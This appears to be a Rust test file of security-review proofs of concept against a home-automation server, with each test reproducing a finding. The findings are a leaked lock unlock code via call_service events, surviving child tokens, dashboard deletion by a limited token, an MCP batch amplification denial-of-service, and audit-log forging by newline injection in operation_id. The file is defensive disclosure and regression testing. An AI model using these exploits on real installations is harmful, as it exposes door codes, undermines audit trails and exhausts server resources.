//! Independent v0.3 security review — proofs of concept.
//! Each test asserts the *vulnerable* behaviour, so a passing test == finding reproduced.
//! (Flip the assertion once fixed.)

use futures::{SinkExt, StreamExt};
use runewatt_core::registry::{DeviceInfo, EntityRegistration};
use runewatt_core::{Attributes, SetStateOptions};
use runewatt_server::{Server, ServerOptions};
use serde_json::{Value, json};
use std::time::Duration;
use tokio_tungstenite::tungstenite::Message;

type Ws = tokio_tungstenite::WebSocketStream<tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>>;

const LOCK: &str = "lock.front_door";

async fn start(dir: &tempfile::TempDir) -> (Server, String) {
    let server = runewatt_server::start(ServerOptions {
        config_dir: dir.path().to_path_buf(),
        bind: "127.0.0.1:0".parse().unwrap(),
        demo: true,
        plugins: runewatt_server::plugins::PluginOptions { enabled: false, ..Default::default() },
        ..Default::default()
    })
    .await
    .unwrap();
    let h = &server.runewatt;
    let area = h.registries.areas.list().into_iter().find(|a| a.name == "Living Room").expect("demo area").area_id;
    let dev = h
        .registries
        .devices
        .get_or_create(DeviceInfo {
            config_entry_id: Some("test".into()),
            identifiers: vec![("test".into(), "lock-1".into())],
            name: Some("Front door".into()),
            suggested_area_id: Some(area.clone()),
            ..Default::default()
        })
        .unwrap();
    h.register_entity(EntityRegistration {
        domain: "lock".into(),
        platform: "test".into(),
        unique_id: "front-door-lock".into(),
        original_name: Some("Front Door".into()),
        device_id: Some(dev.id),
        suggested_object_id: Some("front_door".into()),
        ..Default::default()
    })
    .unwrap();
    let mut a = Attributes::new();
    a.insert("friendly_name".into(), json!("Front Door"));
    h.states.set(runewatt_core::EntityId::new(LOCK).unwrap(), "locked", a, SetStateOptions::default()).unwrap();
    (server, area)
}

async fn recv_timeout(ws: &mut Ws, d: Duration) -> Option<Value> {
    loop {
        match tokio::time::timeout(d, ws.next()).await {
            Err(_) => return None,
            Ok(None) | Ok(Some(Err(_))) => return Some(json!({"type": "__closed"})),
            Ok(Some(Ok(Message::Text(t)))) => return Some(serde_json::from_str(&t).unwrap()),
            Ok(Some(Ok(Message::Close(_)))) => return Some(json!({"type": "__closed"})),
            Ok(Some(Ok(_))) => continue,
        }
    }
}
async fn recv(ws: &mut Ws) -> Value {
    recv_timeout(ws, Duration::from_secs(5)).await.expect("timeout")
}
async fn send(ws: &mut Ws, v: Value) {
    ws.send(Message::Text(v.to_string().into())).await.unwrap();
}
async fn connect(server: &Server, token: &str) -> Ws {
    let (mut ws, _) = tokio_tungstenite::connect_async(format!("ws://{}/api/websocket", server.local_addr)).await.unwrap();
    assert_eq!(recv(&mut ws).await["type"], "auth_required");
    send(&mut ws, json!({"type": "auth", "access_token": token})).await;
    let m = recv(&mut ws).await;
    assert_eq!(m["type"], "auth_ok", "{m}");
    ws
}
async fn call(ws: &mut Ws, id: u64, mut msg: Value) -> Value {
    msg["id"] = json!(id);
    send(ws, msg).await;
    loop {
        let m = recv(ws).await;
        if m["id"] == id && m["type"] == "result" {
            return m;
        }
    }
}
async fn mint_with(server: &Server, creator: &str, scopes: &[&str]) -> Value {
    let mut ws = connect(server, creator).await;
    call(&mut ws, 1, json!({"type": "runewatt/tokens/create", "name": "poc", "scopes": scopes})).await
}
async fn mint(server: &Server, scopes: &[&str]) -> String {
    let r = mint_with(server, &server.initial_token.clone().unwrap(), scopes).await;
    assert_eq!(r["success"], true, "{r}");
    r["result"]["token"].as_str().unwrap().to_owned()
}

/// F-M1: a `states:read:light.*` + `events:subscribe:call_service` token sees call_service
/// events for the LOCK when the call targets it by area_id / device_id — including the
/// service data (here: the unlock code). event_visible() only looks at `entity_id`.
#[tokio::test]
async fn call_service_event_leaks_unreadable_targets_via_area_id() {
    let dir = tempfile::tempdir().unwrap();
    let (server, area) = start(&dir).await;
    let spy = mint(&server, &["states:read:light.*", "events:subscribe:call_service"]).await;
    let mut ws = connect(&server, &spy).await;
    let r = call(&mut ws, 1, json!({"type": "subscribe_events", "event_type": "call_service"})).await;
    assert_eq!(r["success"], true, "{r}");

    // A lock integration (any plugin owning lock.* would register this).
    let _ = server.runewatt.services.register_fn("lock", "unlock", Default::default(), |_c| async { Ok(None) });
    let mut admin = connect(&server, &server.initial_token.clone().unwrap()).await;
    // Admin unlocks the front door by room, with a code.
    let r = call(&mut admin, 1, json!({"type": "call_service", "domain": "lock", "service": "unlock",
        "service_data": {"code": "4711"}, "target": {"area_id": area}})).await;
    assert_eq!(r["success"], true, "{r}");

    let mut leaked = None;
    while let Some(m) = recv_timeout(&mut ws, Duration::from_secs(2)).await {
        if m["type"] == "event" {
            leaked = Some(m);
            break;
        }
    }
    let m = leaked.expect("expected the leak to reproduce");
    println!("LEAK to light-only token: {m}");
    assert_eq!(m["event"]["data"]["domain"], "lock");
    assert_eq!(m["event"]["data"]["service_data"]["code"], "4711");
}

/// F-L: a token's children survive the parent's revocation (no cascade, no parent link).
#[tokio::test]
async fn revoking_a_token_does_not_revoke_tokens_it_minted() {
    let dir = tempfile::tempdir().unwrap();
    let (server, _) = start(&dir).await;
    let stolen = mint(&server, &["tokens:manage", "states:read:*"]).await;
    let child = mint_with(&server, &stolen, &["states:read:*"]).await;
    let child_tok = child["result"]["token"].as_str().unwrap().to_owned();
    // Owner revokes the stolen token.
    let p = server.runewatt.clone();
    let _ = p;
    let mut admin = connect(&server, &server.initial_token.clone().unwrap()).await;
    let list = call(&mut admin, 1, json!({"type": "runewatt/tokens/list"})).await;
    let stolen_id = list["result"].as_array().unwrap().iter().find(|t| t["scopes"] == json!(["tokens:manage", "states:read:*"])).unwrap()["id"].clone();
    let r = call(&mut admin, 2, json!({"type": "runewatt/tokens/revoke", "token_id": stolen_id})).await;
    assert_eq!(r["success"], true);
    // The child still works.
    let resp = reqwest::Client::new()
        .get(format!("http://{}/api/states", server.local_addr))
        .bearer_auth(&child_tok)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200, "child token minted by the revoked token still authenticates");
    // And nothing in the record links it to the revoked parent.
    println!("child record: {}", child["result"]["record"]);
    assert!(child["result"]["record"].get("parent_id").is_none());
}

/// F-L: dashboards:write without states:read:* is refused `save` (to protect the owner's
/// dashboards from a filtered view) — but may still delete them, and `import` persists themes
/// before the refusal.
#[tokio::test]
async fn limited_dashboard_writer_can_delete_owner_dashboards_and_import_writes_themes_before_refusal() {
    let dir = tempfile::tempdir().unwrap();
    let (server, _) = start(&dir).await;
    let mut admin = connect(&server, &server.initial_token.clone().unwrap()).await;
    let d = json!({"format": 1, "id": "owner", "title": "Owner", "sections": [{"id": "s", "cards": [
        {"id": "a", "type": "tile", "entity": "lock.front_door"}]}]});
    let r = call(&mut admin, 1, json!({"type": "runewatt/dashboards/save", "dashboard": d})).await;
    assert_eq!(r["success"], true, "{r}");

    let w = mint(&server, &["dashboards:write", "states:read:light.*"]).await;
    let mut ws = connect(&server, &w).await;
    let r = call(&mut ws, 1, json!({"type": "runewatt/dashboards/save", "dashboard": d})).await;
    assert_eq!(r["success"], false, "save is refused: {r}");

    let theme: Value = serde_json::from_slice(&std::fs::read(
        "/home/claude/runewatt/crates/runewatt-pkg/tests/fixtures/dashboard-themes/valid/full.json",
    ).unwrap()).unwrap();
    let r = call(&mut ws, 2, json!({"type": "runewatt/dashboards/import", "document": {"dashboard": d, "themes": [theme]}})).await;
    assert_eq!(r["success"], false, "import refused: {r}");
    let themes = call(&mut admin, 3, json!({"type": "runewatt/dashboards/themes/list"})).await;
    println!("themes after refused import: {}", themes["result"].as_array().unwrap().len());
    assert!(themes["result"].as_array().unwrap().iter().any(|t| t["source"] == "user"), "theme was persisted although import was refused");

    let r = call(&mut ws, 3, json!({"type": "runewatt/dashboards/delete", "dashboard_id": "owner"})).await;
    assert_eq!(r["success"], true, "a token that may not save over the owner's dashboard may delete it: {r}");
}

/// F-M3: MCP accepts unbounded JSON-RPC batches; 1 MiB of request turns into a response that is
/// orders of magnitude larger, all built in memory before the reply is written.
#[tokio::test]
async fn mcp_batch_amplification() {
    let dir = tempfile::tempdir().unwrap();
    let (server, _) = start(&dir).await;
    let t = mint(&server, &["mcp", "states:read:*", "config:read"]).await;
    let one = json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "call_api", "arguments": {"operation_id": "get_services"}}});
    let n = 2000;
    let batch: Vec<Value> = (0..n).map(|i| { let mut m = one.clone(); m["id"] = json!(i); m }).collect();
    let body = serde_json::to_vec(&batch).unwrap();
    let started = std::time::Instant::now();
    let resp = reqwest::Client::new()
        .post(format!("http://{}/api/mcp", server.local_addr))
        .bearer_auth(&t)
        .header("content-type", "application/json")
        .header("accept", "application/json")
        .body(body.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200);
    let out = resp.bytes().await.unwrap();
    println!(
        "MCP batch: request {} KiB ({} calls) -> response {} KiB in {:?} (x{:.0} amplification)",
        body.len() / 1024, n, out.len() / 1024, started.elapsed(), out.len() as f64 / body.len() as f64
    );
    assert!(out.len() > 20 * body.len());
}

/// F-L: MCP audit lines carry the agent-supplied operation_id verbatim (newlines included),
/// so an agent can forge audit records.
#[tokio::test]
async fn mcp_audit_log_injection() {
    use std::sync::{Arc, Mutex};
    #[derive(Clone, Default)]
    struct Buf(Arc<Mutex<Vec<u8>>>);
    impl std::io::Write for Buf {
        fn write(&mut self, b: &[u8]) -> std::io::Result<usize> { self.0.lock().unwrap().extend_from_slice(b); Ok(b.len()) }
        fn flush(&mut self) -> std::io::Result<()> { Ok(()) }
    }
    let buf = Buf::default();
    let b2 = buf.clone();
    // Same formatter as runewatt-server's main(), just writing into a buffer.
    let sub = tracing_subscriber::fmt().with_ansi(false).with_writer(move || b2.clone()).with_env_filter("info").finish();
    let _g = tracing::subscriber::set_default(sub);

    let dir = tempfile::tempdir().unwrap();
    let (server, _) = start(&dir).await;
    let t = mint(&server, &["mcp"]).await;
    let forged = "x\n2026-11-25T12:00:00.000000Z  INFO runewatt::audit: token created actor=Owner token=tok_FAKE scopes=admin";
    let req = json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "call_api", "arguments": {"operation_id": forged}}});
    reqwest::Client::new().post(format!("http://{}/api/mcp", server.local_addr)).bearer_auth(&t).json(&req).send().await.unwrap();
    tokio::time::sleep(Duration::from_millis(200)).await;
    let log = String::from_utf8_lossy(&buf.0.lock().unwrap()).to_string();
    let forged_line = log.lines().find(|l| l.starts_with("2026-11-25T12:00:00.000000Z  INFO runewatt::audit: token created")).map(str::to_owned);
    println!("forged audit line: {forged_line:?}");
    assert!(forged_line.is_some(), "log:\n{log}");
}

/// F-M3 (realistic house): get_states hits the 128 KiB per-call cap, so each batched call
/// costs ~256 KiB (text + structuredContent copies) of server memory.
#[tokio::test]
async fn mcp_batch_amplification_large_house() {
    let dir = tempfile::tempdir().unwrap();
    let (server, _) = start(&dir).await;
    for i in 0..1500 {
        let mut a = Attributes::new();
        a.insert("friendly_name".into(), json!(format!("Sensor number {i} in some room")));
        a.insert("unit_of_measurement".into(), json!("°C"));
        server.runewatt.states.set(runewatt_core::EntityId::new(&format!("sensor.s{i}")).unwrap(), "21.5", a, SetStateOptions::default()).unwrap();
    }
    let t = mint(&server, &["mcp", "states:read:*"]).await;
    let one = json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "call_api", "arguments": {"operation_id": "get_states"}}});
    let n = 800;
    let batch: Vec<Value> = (0..n).map(|i| { let mut m = one.clone(); m["id"] = json!(i); m }).collect();
    let body = serde_json::to_vec(&batch).unwrap();
    let started = std::time::Instant::now();
    let resp = reqwest::Client::new()
        .post(format!("http://{}/api/mcp", server.local_addr))
        .bearer_auth(&t)
        .header("content-type", "application/json")
        .body(body.clone())
        .send().await.unwrap();
    let out = resp.bytes().await.unwrap();
    println!(
        "MCP batch (1500 entities): request {} KiB ({} calls) -> response {} MiB in {:?} (x{:.0}); a 1 MiB request (~{} calls) => ~{} MiB",
        body.len() / 1024, n, out.len() >> 20, started.elapsed(), out.len() as f64 / body.len() as f64,
        (1 << 20) / (body.len() / n), ((out.len() / n) * ((1 << 20) / (body.len() / n))) >> 20
    );
    assert!(out.len() > 100 << 20);
}
